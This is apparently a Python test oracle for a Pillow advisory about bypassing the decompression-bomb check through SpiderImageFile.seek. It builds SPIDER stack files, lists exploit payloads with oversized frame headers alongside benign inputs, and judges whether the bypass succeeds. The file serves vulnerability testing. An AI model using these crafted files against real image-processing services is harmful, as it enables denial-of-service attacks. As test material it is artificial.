"""GHSA-g842-9rc4-69pw: decompression bomb check bypass in SpiderImageFile.seek.

The fixed release calls Image._decompression_bomb_check(self.size) after seek()
re-parses the frame header. In the vulnerable release, seek() can give the image
any size an attacker-controlled frame header asks for.

The oracle writes a small SPIDER stack file, opens it with Image.open, and seeks.
MAX_IMAGE_PIXELS is lowered and DecompressionBombWarning is turned into an
error. The exploit's effect: seek() returns and leaves the image at a size
above the pixel limit, with no warning or error. The fixed release raises at
that point. Images that size are never loaded (no large allocation).
"""

import array
import hashlib
import os
import struct
import sys
import warnings

PAYLOAD_DESCRIPTION = (
    'an object {"frames": [[width, height], ...], "seek": int or list of ints, '
    '"endian": "big" | "little" (optional, default "big")} describing a SPIDER '
    "stack file. The stack header uses the dimensions of frames[0], and each "
    "frame has its own header with the dimensions given for it. The oracle opens "
    'the file with PIL.Image.open(..., formats=["SPIDER"]), then calls '
    "SpiderImageFile.seek for each frame number in 'seek' and loads the pixels if "
    "the final size is within the pixel limit. A plain list is taken as 'frames' "
    "and seeks to the last frame."
)

EXPLOITS = [
    {"frames": [[1, 1], [40000, 40000]], "seek": 1},
    {"frames": [[2, 2], [600, 500]], "seek": 1, "endian": "little"},
    {"frames": [[4, 4], [4, 4], [30000, 50000]], "seek": 2},
]

BENIGN = [
    {"frames": [[8, 8], [8, 8]], "seek": 1},
    {"frames": [[16, 4], [16, 4], [16, 4]], "seek": 2, "endian": "little"},
    {"frames": [[3, 5], [3, 5], [3, 5]], "seek": 1},
    {"frames": [[1, 1], [1, 1]], "seek": 1},
    {"frames": [[10, 10]], "seek": 0},
    {"frames": [[1000, 1], [1000, 1]], "seek": 1},
    {"frames": [[1, 700], [1, 700]], "seek": 1, "endian": "little"},
    {"frames": [[500, 500], [500, 500]], "seek": 1},
    {"frames": [[7, 7], [7, 7], [7, 7], [7, 7], [7, 7]], "seek": 3},
    [[2, 3], [2, 3], [2, 3], [2, 3]],
    {"frames": [[6, 6], [6, 6]], "seek": 0, "endian": "little"},
]

_LIMIT = 250_000
_HDRLEN = 1024
_MAX_FRAMES = 256
_MAX_SEEKS = 64
_MAX_DIM = 10_000_000
_MAX_DATA_PIXELS = 1_000_000


def _int(v, default=0):
    if isinstance(v, bool):
        return int(v)
    if isinstance(v, int):
        return v
    if isinstance(v, float) and v == v and abs(v) < 1e18 and v == int(v):
        return int(v)
    if isinstance(v, str):
        try:
            return int(v.strip())
        except ValueError:
            return default
    return default


def _norm(payload):
    if isinstance(payload, list):
        payload = {"frames": payload}
    if not isinstance(payload, dict):
        payload = {}
    raw = payload.get("frames")
    if not isinstance(raw, list) or not raw:
        raw = [[1, 1]]
    frames = []
    for fr in raw[:_MAX_FRAMES]:
        if isinstance(fr, dict):
            w, h = _int(fr.get("width"), 1), _int(fr.get("height"), 1)
        elif isinstance(fr, (list, tuple)) and len(fr) >= 2:
            w, h = _int(fr[0], 1), _int(fr[1], 1)
        else:
            w, h = 1, 1
        w = max(-_MAX_DIM, min(_MAX_DIM, w))
        h = max(-_MAX_DIM, min(_MAX_DIM, h))
        frames.append((w, h))
    seek = payload.get("seek", len(frames) - 1)
    if not isinstance(seek, list):
        seek = [seek]
    seeks = [_int(s, 0) for s in seek[:_MAX_SEEKS]]
    big = str(payload.get("endian", "big")).lower() != "little"
    return frames, seeks, big


def _header(w, h, istack, imgnum, nimages, big):
    vals = [0.0] * (_HDRLEN // 4)
    vals[0] = 1.0  # nslice
    vals[1] = float(h)  # nrow
    vals[2] = float(h)  # irec
    vals[4] = 1.0  # iform (2D)
    vals[11] = float(w)  # nsam
    vals[12] = 1.0  # labrec
    vals[21] = float(_HDRLEN)  # labbyt
    vals[22] = float(_HDRLEN)  # lenbyt
    vals[23] = float(istack)
    vals[25] = float(nimages)  # maxim
    vals[26] = float(imgnum)
    return struct.pack((">" if big else "<") + "%df" % len(vals), *vals)


def _frame_data(idx, npix, big):
    if npix <= 0 or npix > _MAX_DATA_PIXELS:
        return b""
    a = array.array("f", (float((i * 7 + idx * 13) % 256) for i in range(npix)))
    native_big = sys.byteorder == "big"
    if native_big != big:
        a.byteswap()
    return a.tobytes()


def _build(path, frames, big):
    w0, h0 = frames[0]
    npix0 = w0 * h0
    n = len(frames)
    with open(path, "wb") as f:
        f.write(_header(w0, h0, 2, 0, n, big))
        for i, (w, h) in enumerate(frames):
            f.write(_header(w, h, 0, i + 1, n, big))
            f.write(_frame_data(i, npix0, big))


def setup(workdir):
    d = os.path.realpath(os.path.join(workdir, "spider_oracle"))
    os.makedirs(d, exist_ok=True)
    return {"dir": d, "path": os.path.join(d, "stack.spi"), "limit": _LIMIT}


def invoke(func, ctx, payload):
    from PIL import Image
    from PIL import SpiderImagePlugin  # noqa: F401  (registers the plugin)

    frames, seeks, big = _norm(payload)
    path = ctx["path"]
    if os.path.exists(path):
        os.remove(path)
    _build(path, frames, big)

    old_limit = Image.MAX_IMAGE_PIXELS
    Image.MAX_IMAGE_PIXELS = ctx["limit"]
    try:
        with warnings.catch_warnings():
            warnings.simplefilter("error", Image.DecompressionBombWarning)
            with Image.open(path, formats=["SPIDER"]) as im:
                sizes = []
                for fr in seeks:
                    func(im, fr)
                    sizes.append([int(im.size[0]), int(im.size[1])])
                w, h = im.size
                digest = None
                if w > 0 and h > 0 and w * h <= ctx["limit"]:
                    im.load()
                    digest = hashlib.sha256(im.tobytes()).hexdigest()
                return {
                    "sizes": sizes,
                    "size": [int(w), int(h)],
                    "frame": im.tell(),
                    "mode": im.mode,
                    "digest": digest,
                }
    finally:
        Image.MAX_IMAGE_PIXELS = old_limit


def exploited(ctx, payload, result):
    if not isinstance(result, dict):
        return False
    limit = ctx["limit"]
    sizes = list(result.get("sizes") or [])
    if result.get("size"):
        sizes.append(result["size"])
    for s in sizes:
        try:
            w, h = int(s[0]), int(s[1])
        except (TypeError, ValueError, IndexError):
            continue
        if w * h > limit:
            return True
    return False


def hostile(ctx, payload):
    frames, _, _ = _norm(payload)
    for w, h in frames:
        if w <= 0 or h <= 0 or w * h > ctx["limit"]:
            return True
    return False
